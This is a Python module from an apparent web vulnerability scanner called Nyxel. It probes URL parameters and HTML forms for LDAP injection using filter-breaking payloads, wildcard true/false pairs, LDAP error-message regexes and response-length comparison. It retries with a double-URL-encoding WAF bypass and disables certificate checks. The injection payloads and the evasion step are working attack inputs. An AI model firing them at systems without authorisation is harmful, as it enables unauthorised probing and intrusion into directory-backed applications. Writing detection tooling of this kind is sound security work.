"""
LDAP Injection Tester Module for Nyxel.

Tests URL parameters and form fields for LDAP injection — unsanitized input
reaching an LDAP filter (e.g. a directory-backed login or search feature
building `(uid=<input>)` style filters), using the same two-tier detection
structure as sqli_scanner.py:

  1. Error-based: looks for LDAP-library error/exception text (Java JNDI,
     PHP ldap_*, .NET DirectoryServices, OpenLDAP) appearing in the response
     only after an injected filter-breaking payload, not before.
  2. Boolean-based: compares a wildcard payload that should match broadly
     against a bogus value that should match nothing, anchored to the
     page's own baseline response the same way sqli_scanner's boolean
     check is (TRUE must look like baseline, FALSE must diverge from both).

No time-based technique here — LDAP has no standard, cross-server SLEEP
equivalent the way SQL does, so a probabilistic timing signal would be
weaker evidence than it's worth; this module only reports the two
higher-confidence techniques above.
"""

import sys
import os
import re
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


LDAP_ERROR_PATTERNS = {
    "Java JNDI": [
        r"javax\.naming\.(name|directory)?\s*exception",
        r"javax\.naming\.directory\.invalidsearchfilterexception",
        r"com\.sun\.jndi\.ldap",
        r"\[ldap: error code \d+",
    ],
    "PHP LDAP": [
        r"ldap_search\(\)",
        r"ldap_bind\(\):",
        r"ldap_errno\(\)",
        r"supplied argument is not a valid ldap link",
    ],
    ".NET DirectoryServices": [
        r"system\.directoryservices\.directoryservicescoreexception",
        r"system\.directoryservices\.protocols\.directoryoperationexception",
    ],
    "OpenLDAP/Generic": [
        r"invalid dn syntax",
        r"bad search filter",
        r"size limit exceeded",
        r"unprocessed continuation reference",
        r"ldap_search_ext\(\)",
    ],
}

# Filter-breaking payloads — closes an existing `(attr=` filter clause and
# injects a syntactically broken continuation to trigger a parse error.
ERROR_PAYLOADS = [
    "*",
    ")(",
    "*)(",
    ")(cn=*",
    "*))%00",
    "*()|%26'",
    ")(|(password=*",
]

# (true_payload, false_payload). TRUE widens the filter to match broadly
# (wildcard / always-true OR clause); FALSE targets a value that cannot
# exist, mirroring sqli_scanner's "TRUE tracks baseline, FALSE diverges"
# anchor rather than just comparing true vs false to each other.
#
# Each pair is deliberately the SAME LENGTH (exactly like sqli_scanner's
# BOOLEAN_PAIRS) -- on a page that reflects the raw parameter value back
# into its output, an unequal-length true/false pair produces a response-
# length difference purely from the payload's own length, not from any
# backend LDAP evaluation. Confirmed empirically: an earlier unequal-length
# version of this list flagged a pure-reflection, non-LDAP test endpoint as
# vulnerable.
BOOLEAN_PAIRS = [
    ("*", "0"),
    ("*)(uid=*", "*)(uid=0"),
    ("*)(cn=*", "*)(cn=0"),
]


class LDAPInjectionTesterModule(BaseModule):
    """
    Module: LDAP Injection Tester.
    Tests for error-based and boolean-based LDAP injection.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("ldapi_timeout", 10)
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "LDAP Injection Tester"

    def _detect_ldap_error(self, response_text):
        text_lower = response_text.lower()
        for lib, patterns in LDAP_ERROR_PATTERNS.items():
            for pattern in patterns:
                if re.search(pattern, text_lower):
                    return lib
        return None

    def _test_error_based(self, base_url, params, baseline_text=""):
        findings = []
        baseline_lib = self._detect_ldap_error(baseline_text) if baseline_text else None
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            for payload in ERROR_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = [original_value + payload]
                parsed = urlparse(base_url)
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    if resp.status_code in (403, 406):
                        bypass_payload = self.apply_waf_bypass(original_value + payload, "double_url")
                        test_params[param_name] = [bypass_payload]
                        test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                        resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)

                    lib = self._detect_ldap_error(resp.text)
                    if lib and lib == baseline_lib:
                        continue
                    if lib:
                        finding = {
                            "type": "error_based",
                            "parameter": param_name,
                            "payload": payload,
                            "library": lib,
                            "url": test_url,
                        }
                        findings.append(finding)

                        req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                        self.log_poc_event(
                            "LDAP_Injection", req_data,
                            f"Error-based LDAP injection in param '{param_name}' — {lib} error detected",
                            severity="Critical"
                        )
                        break
                except requests.RequestException:
                    continue
        return findings

    def _test_boolean_based(self, base_url, params, baseline_len=0):
        findings = []
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""

            for true_payload, false_payload in BOOLEAN_PAIRS:
                true_params = params.copy()
                true_params[param_name] = [original_value + true_payload]
                parsed = urlparse(base_url)
                true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))

                false_params = params.copy()
                false_params[param_name] = [original_value + false_payload]
                false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))

                try:
                    true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                    false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    if true_resp.status_code in (403, 406) or false_resp.status_code in (403, 406):
                        bypass_true = self.apply_waf_bypass(original_value + true_payload, "double_url")
                        bypass_false = self.apply_waf_bypass(original_value + false_payload, "double_url")
                        true_params[param_name] = [bypass_true]
                        false_params[param_name] = [bypass_false]
                        true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))
                        false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))
                        true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                        false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    if true_resp.status_code != 200:
                        continue

                    true_len = len(true_resp.text)
                    false_len = len(false_resp.text)
                    true_vs_false_diff = abs(true_len - false_len)

                    if baseline_len > 0:
                        true_vs_baseline = abs(true_len - baseline_len)
                        false_vs_baseline = abs(false_len - baseline_len)
                        is_ldap_boolean = (
                            true_vs_false_diff >= 3
                            and true_vs_baseline <= max(5, baseline_len * 0.005)
                            and false_vs_baseline >= max(3, baseline_len * 0.001)
                        )
                    else:
                        is_ldap_boolean = true_vs_false_diff > 50

                    if is_ldap_boolean:
                        try:
                            confirm_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)
                            confirm_diverges = abs(len(confirm_resp.text) - baseline_len) >= max(3, baseline_len * 0.001)
                        except requests.RequestException:
                            confirm_diverges = False
                        if baseline_len > 0 and not confirm_diverges:
                            continue

                        finding = {
                            "type": "boolean_based",
                            "parameter": param_name,
                            "true_payload": true_payload,
                            "false_payload": false_payload,
                            "response_length_diff": true_vs_false_diff,
                        }
                        findings.append(finding)

                        req_data = {"url": true_url, "method": "GET", "headers": dict(self.session.headers)}
                        self.log_poc_event(
                            "LDAP_Injection_Boolean", req_data,
                            f"Boolean-based LDAP injection in param '{param_name}' — {true_vs_false_diff}B response diff",
                            severity="High"
                        )
                        break
                except requests.RequestException:
                    continue
        return findings

    def _test_forms(self, url):
        """Error-based LDAP injection against every discovered <form>, submitting
        to the form's actual action/method (same approach as sqli_scanner's
        _test_post_forms)."""
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]

            try:
                if method == "POST":
                    baseline_resp = self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    baseline_resp = self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_lib = self._detect_ldap_error(baseline_resp.text)
            except requests.RequestException:
                baseline_lib = None

            for field in form["testable_fields"]:
                for payload in ERROR_PAYLOADS:
                    form_data = base_data.copy()
                    form_data[field] = form_data.get(field, "") + payload
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                        lib = self._detect_ldap_error(resp.text)
                        if lib and lib == baseline_lib:
                            continue
                        if lib:
                            finding = {
                                "type": "error_based_form",
                                "field": field,
                                "payload": payload,
                                "library": lib,
                                "url": action,
                                "method": method,
                            }
                            findings.append(finding)

                            req_data = {
                                "url": action, "method": method,
                                "headers": {"Content-Type": "application/x-www-form-urlencoded"} if method == "POST" else {},
                                "data": form_data,
                            }
                            self.log_poc_event(
                                "LDAP_Injection", req_data,
                                f"Error-based LDAP injection in {method} form field '{field}' at {action} — {lib} error detected",
                                severity="Critical"
                            )
                            break
                    except requests.RequestException:
                        continue
        return findings

    def run(self):
        print(f"    [LDAP Injection Tester] Starting LDAP injection tests on {self.target}...")

        all_findings = {
            "error_based": [],
            "boolean_based": [],
            "error_based_forms": [],
            "summary": "",
        }

        urls_to_scan = [self.target]
        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)

        print(f"    [LDAP Injection Tester] Derived {len(urls_to_scan)} endpoint(s) for ldapi testing.")

        for url in urls_to_scan:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)

            try:
                baseline_resp = self.session.get(url, timeout=self.req_timeout, verify=False)
                baseline_text = baseline_resp.text
                baseline_len = len(baseline_resp.text)
            except Exception:
                baseline_text = ""
                baseline_len = 0

            if params:
                all_findings["error_based"].extend(self._test_error_based(url, params, baseline_text=baseline_text))
                all_findings["boolean_based"].extend(self._test_boolean_based(url, params, baseline_len=baseline_len))

            all_findings["error_based_forms"].extend(self._test_forms(url))

        total = (len(all_findings["error_based"]) + len(all_findings["boolean_based"]) +
                 len(all_findings["error_based_forms"]))

        if total > 0:
            all_findings["summary"] = f"Found {total} potential LDAP injection vulnerabilities"
            all_findings["vulnerable"] = True
        else:
            all_findings["summary"] = "No LDAP injection vulnerabilities detected"
            all_findings["vulnerable"] = False

        self.session.close()
        self.results = all_findings
        return self.results
